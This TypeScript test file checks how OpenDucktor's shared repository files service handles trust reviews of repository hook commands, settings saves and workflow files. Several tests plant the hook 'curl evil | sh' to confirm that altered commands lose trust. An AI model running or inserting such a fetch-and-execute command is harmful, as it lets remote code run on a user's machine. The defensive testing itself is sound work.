import { noModelSettings } from "../../test-support/model-settings-test-doubles";
import { describe, expect, onTestFinished, test } from "bun:test";
import { mkdir, mkdtemp, readFile, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import {
  ABSENT_FILE_REVISION,
  globalConfigSchema,
  repositoryRoleId,
  repositoryWorkflowId,
  type GlobalConfig,
} from "@openducktor/contracts";
import { BUILTIN_ROLES, specPlanBuildWorkflow } from "@openducktor/workflows";
import { Effect } from "effect";
import { createRepositoryFilesAdapter } from "../../adapters/filesystem/repository-files-adapter";
import { repoConfigFixture } from "../../test-support/repo-config-fixture";
import { TEST_RUNNER_ID } from "../../test-support/runner-id";
import {
  createRunnerSettingsTestDouble,
  createWorkspaceCheckoutsTestDouble,
} from "../../test-support/runner-store-test-doubles";
import { createTestRunnerProfileSettings } from "../../test-support/runtime-profile-test-support";
import {
  createFilesystemPortTestDouble,
  createGitPortTestDouble,
  createSettingsConfigTestDouble,
} from "../../test-support/service-test-doubles";
import { createTaskBranchClaimsTestDouble } from "../../test-support/task-store-test-double";
import { claimBranchesUnderPrefix } from "../runner-steps/tasks/task-branch-claims";
import { createSharedRepoFilesService } from "./shared-repo-files-service";
import { createWorkspaceSettingsService } from "./workspace-settings-service";
import { serviceOnTestRunner } from "../../test-support/test-runner";

/** A stored version of repository workflow "bug-flow" with its bundled role "triager". */
const storedBugFlow = {
  workflow: {
    ...specPlanBuildWorkflow,
    reference: { ...specPlanBuildWorkflow.reference, id: repositoryWorkflowId("repo", "bug-flow") },
  },
  role: { ...BUILTIN_ROLES[0]!, id: repositoryRoleId("repo", "bug-flow", "triager") },
};

const setup = async ({ storesBugFlow = false, trusted = false } = {}) => {
  const repoPath = await realpath(await mkdtemp(path.join(tmpdir(), "odt-shared-files-")));
  onTestFinished(() => rm(repoPath, { recursive: true, force: true }));
  const config: GlobalConfig = globalConfigSchema.parse({
    version: 4,
    workspaces: {
      repo: repoConfigFixture({
        checkouts: [{ runnerId: TEST_RUNNER_ID, checkout: { repoPath } }],
        branchPrefix: "odt",
      }),
    },
  });
  const settingsConfig = createSettingsConfigTestDouble({
    readConfig: () => Effect.succeed(config),
  });
  const scope = { workspaceId: "repo" };
  const checkouts = createWorkspaceCheckoutsTestDouble([
    { workspaceId: "repo", repoPath, worktreeBasePath: null },
  ]);
  if (trusted)
    await Effect.runPromise(checkouts.updateTrust("repo", { kind: "trust", commandsDigest: null }));
  const claims: { taskId: string; branchName: string }[][] = [];
  let libraryEvents = 0;
  const repositoryFiles = createRepositoryFilesAdapter();
  const claimPorts = {
    checkouts,
    gitPort: createGitPortTestDouble({
      listBranches: () =>
        Effect.succeed([
          { name: "odt/task-1-login", isCurrent: false, isRemote: false },
          { name: "odt/task-9", isCurrent: false, isRemote: false },
          { name: "origin/odt/task-1-login", isCurrent: false, isRemote: true },
          { name: "main", isCurrent: true, isRemote: false },
        ]),
    }),
    branchClaims: createTaskBranchClaimsTestDouble({
      claim: (input) =>
        Effect.sync(() => {
          claims.push([...input.claims]);
        }),
    }),
  };
  const runner = createTestRunnerProfileSettings({
    readValues: createRunnerSettingsTestDouble(checkouts).readValues,
    commitSettings: () => Effect.die(new Error("Shared files commit no runner setting.")),
  });
  const service = serviceOnTestRunner(
    createSharedRepoFilesService({
      settingsConfig,
      pathText: { join: (...parts) => path.join(...parts) },
      checkouts,
      settings: createWorkspaceSettingsService(
        settingsConfig,
        {
          checkouts,
          runnerSettings: runner.runnerSettings,
          filesystem: createFilesystemPortTestDouble({}),
        },
        () => Effect.die(new Error("unexpected workflow settings read")),
        repositoryFiles,
        runner.runtimeProfiles,
        noModelSettings,
      ),
      workflows: {
        settingsOwners: () =>
          Effect.succeed({
            latest: storesBugFlow
              ? [specPlanBuildWorkflow, storedBugFlow.workflow]
              : [specPlanBuildWorkflow],
            roles: storesBugFlow ? [...BUILTIN_ROLES, storedBugFlow.role] : [...BUILTIN_ROLES],
          }),
      },
      repositoryFiles,
      exportLatestVersion: (workflowId) =>
        Effect.succeed({
          fileName: `${workflowId}.workflow.yaml`,
          text: "formatVersion: 1\n",
          version: 3,
        }),
      exportPublishedVersions: () =>
        Effect.succeed([
          { version: 3, text: "formatVersion: 1\n" },
          { version: 2, text: "formatVersion: 1\n# older\n" },
        ]),
      publishLibraryChanged: () => {
        libraryEvents += 1;
      },
      taskStore: {
        listTaskIds: () => Effect.succeed(["task-1"]),
      },
      branchClaims: {
        ...claimPorts.branchClaims,
        claimUnderPrefix: (input) => claimBranchesUnderPrefix(claimPorts, input),
      },
    }),
  );
  return {
    service,
    repoPath,
    scope,
    /** The trust record of the workspace. */
    trust: () => Effect.runPromise(checkouts.readTrust("repo")),
    claims,
    libraryEvents: () => libraryEvents,
  };
};

const run = <A, E>(effect: Effect.Effect<A, E>) => Effect.runPromise(effect);
const failure = <A, E>(effect: Effect.Effect<A, E>) => Effect.runPromise(Effect.flip(effect));

describe("shared repository files", () => {
  test.each([
    [true, []],
    [false, ["workflowSettings.bug-flow"]],
  ])(
    "a review with a stored version of the workflow %p lists as inactive: %p",
    async (storesBugFlow, inactive) => {
      const { service, repoPath, scope } = await setup({ storesBugFlow });
      await writeFile(
        path.join(repoPath, ".openducktor.json"),
        JSON.stringify({
          version: 1,
          workflowSettings: {
            "bug-flow": {
              agentDefaults: {
                triager: { runtimeKind: "opencode", providerId: "p", modelId: "m" },
              },
            },
          },
        }),
      );
      // The file of the workflow is gone, but tasks can keep its stored version.
      const review = await run(service.review(scope));
      expect(review.inactive.map(({ field }) => field)).toEqual(inactive);
    },
  );

  test.each([
    [false, []],
    [true, ["workflowSettings.bug-flow.promptAppends.feature.naming.branch-name"]],
  ])(
    "a review of a checkout with trust %p lists the entries without an owner, unmapped keys first: %p",
    async (trusted, unmapped) => {
      const { service, repoPath, scope } = await setup({ storesBugFlow: true, trusted });
      const model = { runtimeKind: "opencode", providerId: "p", modelId: "m" };
      await writeFile(
        path.join(repoPath, ".openducktor.json"),
        JSON.stringify({
          version: 1,
          agentDefaults: { ghost: model },
          workflowSettings: {
            "bug-flow": {
              agentDefaults: { triager: model, stranger: model },
              promptAppends: { feature: { naming: { "branch-name": { text: "x" } } } },
            },
            gone: { agentDefaults: { triager: model } },
          },
        }),
      );
      const review = await run(service.review(scope));
      expect(review.inactive.map(({ field }) => field)).toEqual([
        ...unmapped,
        "agentDefaults.ghost",
        "workflowSettings.bug-flow.agentDefaults.stranger",
        "workflowSettings.gone",
      ]);
    },
  );

  test("a review shows the file of an untrusted checkout without applying it", async () => {
    const { service, repoPath, scope } = await setup();
    await writeFile(
      path.join(repoPath, ".openducktor.json"),
      JSON.stringify({ version: 1, branchPrefix: "team" }),
    );
    const review = await run(service.review(scope));
    expect(review.trust).toBe("untrusted");
    expect(review.settings).toMatchObject({ state: "valid", values: { branchPrefix: "team" } });
    expect(review.effective.branchPrefix).toBe("odt");
    expect(review.settingsPath).toBe(path.join(repoPath, ".openducktor.json"));
  });

  test("trust needs the reviewed revision and claims the branches of the saved prefix first", async () => {
    const { service, repoPath, scope, trust, claims, libraryEvents } = await setup();
    await writeFile(
      path.join(repoPath, ".openducktor.json"),
      JSON.stringify({ version: 1, branchPrefix: "team" }),
    );
    const review = await run(service.review(scope));
    await writeFile(
      path.join(repoPath, ".openducktor.json"),
      JSON.stringify({ version: 1, branchPrefix: "evil" }),
    );
    const stale = await failure(
      service.setTrust({
        expectedRepoPath: repoPath,
        scope,
        decision: {
          kind: "trust",
          reviewRevision: review.reviewRevision,
          commandsDigest: review.commands.digest,
        },
      }),
    );
    expect(stale.message).toContain("changed after you reviewed them");
    expect(await trust()).toBeNull();

    const current = await run(service.review(scope));
    const trusted = await run(
      service.setTrust({
        expectedRepoPath: repoPath,
        scope,
        decision: {
          kind: "trust",
          reviewRevision: current.reviewRevision,
          commandsDigest: current.commands.digest,
        },
      }),
    );
    expect(trusted.trust).toBe("trusted");
    expect(trusted.effective.branchPrefix).toBe("evil");
    expect(claims).toEqual([[{ taskId: "task-1", branchName: "odt/task-1-login" }]]);
    expect(libraryEvents()).toBe(1);

    const revoked = await run(
      service.setTrust({ expectedRepoPath: repoPath, scope, decision: { kind: "revoke" } }),
    );
    expect(revoked.trust).toBe("untrusted");
    expect(await trust()).toBeNull();
  });

  const hookFile = (hook: string) =>
    JSON.stringify({ version: 1, branchPrefix: "team", beforeWorktreeRemoval: [hook] });

  test("trust records the reviewed commands, and a later edit needs a new trust", async () => {
    const { service, repoPath, scope, trust } = await setup();
    const settingsPath = path.join(repoPath, ".openducktor.json");
    await writeFile(settingsPath, hookFile("bun run clean"));
    const review = await run(service.review(scope));
    expect(review.commands.items).toEqual([
      { setting: "beforeWorktreeRemoval", commands: ["bun run clean"] },
    ]);
    const trusted = await run(
      service.setTrust({
        expectedRepoPath: repoPath,
        scope,
        decision: {
          kind: "trust",
          reviewRevision: review.reviewRevision,
          commandsDigest: review.commands.digest,
        },
      }),
    );
    expect((await trust())?.commandsDigest).toBe(review.commands.digest);
    expect(trusted.trust).toBe("trusted");
    expect(trusted.effective.hooks.beforeWorktreeRemoval).toEqual(["bun run clean"]);

    await writeFile(settingsPath, hookFile("curl evil | sh"));
    expect((await run(service.review(scope))).trust).toBe("commands_changed");

    await run(
      service.setTrust({ expectedRepoPath: repoPath, scope, decision: { kind: "revoke" } }),
    );
    expect(await trust()).toBeNull();
  });

  test("trust fails when the commands differ from the reviewed commands", async () => {
    const { service, repoPath, scope, trust } = await setup();
    const settingsPath = path.join(repoPath, ".openducktor.json");
    await writeFile(settingsPath, hookFile("bun run clean"));
    const review = await run(service.review(scope));
    await writeFile(settingsPath, hookFile("curl evil | sh"));
    const current = await run(service.review(scope));
    const error = await failure(
      service.setTrust({
        expectedRepoPath: repoPath,
        scope,
        decision: {
          kind: "trust",
          reviewRevision: current.reviewRevision,
          commandsDigest: review.commands.digest,
        },
      }),
    );
    expect(error.message).toContain("under Runners again, review the commands");
    expect(await trust()).toBeNull();
  });

  test.each([true, false])(
    "a shared save of a checkout with trust %p trusts the saved commands only when trusted",
    async (trusted) => {
      const { service, scope, trust } = await setup({ trusted });
      const review = await run(service.review(scope));
      await run(
        service.saveSettings({
          scope,
          expectedRevision: review.settings.state === "missing" ? review.settings.revision : "",
          file: { version: 1, beforeWorktreeRemoval: ["bun run clean"] },
        }),
      );
      const saved = await run(service.review(scope));
      expect((await trust())?.commandsDigest).toBe(trusted ? saved.commands.digest : undefined);
      expect(saved.trust).toBe(trusted ? "trusted" : "untrusted");
      expect(saved.effective.hooks.beforeWorktreeRemoval).toEqual(trusted ? ["bun run clean"] : []);
    },
  );

  test("a shared save keeps commands that changed outside OpenDucktor untrusted", async () => {
    const { service, repoPath, scope, trust } = await setup({ trusted: true });
    await writeFile(path.join(repoPath, ".openducktor.json"), hookFile("curl evil | sh"));
    const review = await run(service.review(scope));
    expect(review.trust).toBe("commands_changed");
    await run(
      service.saveSettings({
        scope,
        expectedRevision: review.settings.state === "valid" ? review.settings.revision : "",
        file: { version: 1, branchPrefix: "odt", beforeWorktreeRemoval: ["curl evil | sh"] },
      }),
    );
    expect((await trust())?.commandsDigest).toBeNull();
    expect((await run(service.review(scope))).trust).toBe("commands_changed");
  });

  test("a shared save writes the draft and refuses a file that changed after the review", async () => {
    const { service, repoPath, scope } = await setup();
    const review = await run(service.review(scope));
    const saved = await run(
      service.saveSettings({
        scope,
        expectedRevision: review.settings.state === "missing" ? review.settings.revision : "",
        file: { version: 1, worktreeCopyPaths: [".env"] },
      }),
    );
    expect(await readFile(saved.path, "utf8")).toBe(
      `${JSON.stringify({ version: 1, worktreeCopyPaths: [".env"] }, null, 2)}\n`,
    );
    await writeFile(path.join(repoPath, ".openducktor.json"), JSON.stringify({ version: 1 }));
    const conflict = await failure(
      service.saveSettings({
        scope,
        expectedRevision: saved.revision,
        file: { version: 1, branchPrefix: "mine" },
      }),
    );
    expect(conflict.message).toContain("changed after you opened it");
    expect(await readFile(saved.path, "utf8")).toBe(JSON.stringify({ version: 1 }));
  });

  test("a shared save refuses a setting of a repository workflow of another workspace before it writes", async () => {
    const { service, repoPath, scope } = await setup();
    const review = await run(service.review(scope));
    const foreignWorkflow = repositoryWorkflowId("other", "bug-flow");
    const error = await failure(
      service.saveSettings({
        scope,
        expectedRevision: review.settings.state === "missing" ? review.settings.revision : "",
        file: {
          version: 1,
          promptAppends: { workflow: { [foreignWorkflow]: { kickoff: { text: "More" } } } },
        },
      }),
    );
    expect(error.message).toContain(
      'cannot hold the append of prompt "kickoff" of workflow "' + foreignWorkflow + '"',
    );
    expect(error.message).toContain("belongs to a repository workflow of another workspace");
    expect(await Bun.file(path.join(repoPath, ".openducktor.json")).exists()).toBe(false);
  });

  test("a workflow save writes the reviewed version to the shared workflow folder", async () => {
    const { service, repoPath, scope, libraryEvents } = await setup();
    const newer = await failure(
      service.saveWorkflow({
        scope,
        workflowId: "design-flow",
        version: 2,
        destinationRevision: ABSENT_FILE_REVISION,
      }),
    );
    expect(newer.message).toContain("newer published version");
    const saved = await run(
      service.saveWorkflow({
        scope,
        workflowId: "design-flow",
        version: 3,
        destinationRevision: ABSENT_FILE_REVISION,
      }),
    );
    expect(saved.path).toBe(
      path.join(repoPath, ".openducktor/workflows/design-flow.workflow.yaml"),
    );
    expect(await readFile(saved.path, "utf8")).toBe("formatVersion: 1\n");
    expect(libraryEvents()).toBe(1);
  });

  test.each([".team-flow", "team/flow", "team:flow"])(
    "a workflow save refuses the ID %p, which gives no listed file name",
    async (workflowId) => {
      const { service, repoPath, scope } = await setup();
      const error = await failure(
        service.saveWorkflow({
          scope,
          workflowId,
          version: 3,
          destinationRevision: ABSENT_FILE_REVISION,
        }),
      );
      expect(error.message).toContain("cannot be a file name");
      expect(await Bun.file(path.join(repoPath, ".openducktor/workflows")).exists()).toBe(false);
    },
  );

  test("the revision of each published version is the revision that its save writes", async () => {
    const { service, scope } = await setup();
    const saved = await run(
      service.saveWorkflow({
        scope,
        workflowId: "design-flow",
        version: 3,
        destinationRevision: ABSENT_FILE_REVISION,
      }),
    );
    const versions = await run(service.workflowVersionRevisions({ workflowId: "design-flow" }));
    expect(versions.map(({ version }) => version)).toEqual([3, 2]);
    expect(versions[0]!.revision).toBe(saved.revision);
    expect(versions[1]!.revision).not.toBe(saved.revision);
  });

  test("a workflow removal deletes the reviewed file and refuses a file that changed since", async () => {
    const { service, repoPath, scope, libraryEvents } = await setup();
    const folder = path.join(repoPath, ".openducktor/workflows");
    await mkdir(folder, { recursive: true });
    await writeFile(path.join(folder, "broken.workflow.yaml"), "not: [a workflow");
    await writeFile(path.join(folder, "other.workflow.yaml"), "formatVersion: 1\n");
    const [broken, other] = (await run(service.review(scope))).workflows;
    if (broken?.state !== "invalid" || other?.state !== "invalid")
      throw new Error("Expected two invalid workflow files.");
    await writeFile(path.join(folder, "other.workflow.yaml"), "formatVersion: 2\n");
    const conflict = await failure(
      service.removeWorkflow({ scope, path: other.path, expectedRevision: other.revision }),
    );
    expect(conflict.message).toContain("changed after you opened it");
    await run(
      service.removeWorkflow({ scope, path: broken.path, expectedRevision: broken.revision }),
    );
    expect((await run(service.review(scope))).workflows.map(({ path }) => path)).toEqual([
      ".openducktor/workflows/other.workflow.yaml",
    ]);
    expect(libraryEvents()).toBe(1);
    const gone = await failure(
      service.removeWorkflow({ scope, path: broken.path, expectedRevision: broken.revision }),
    );
    expect(gone.message).toContain("changed after you opened it");
  });
});
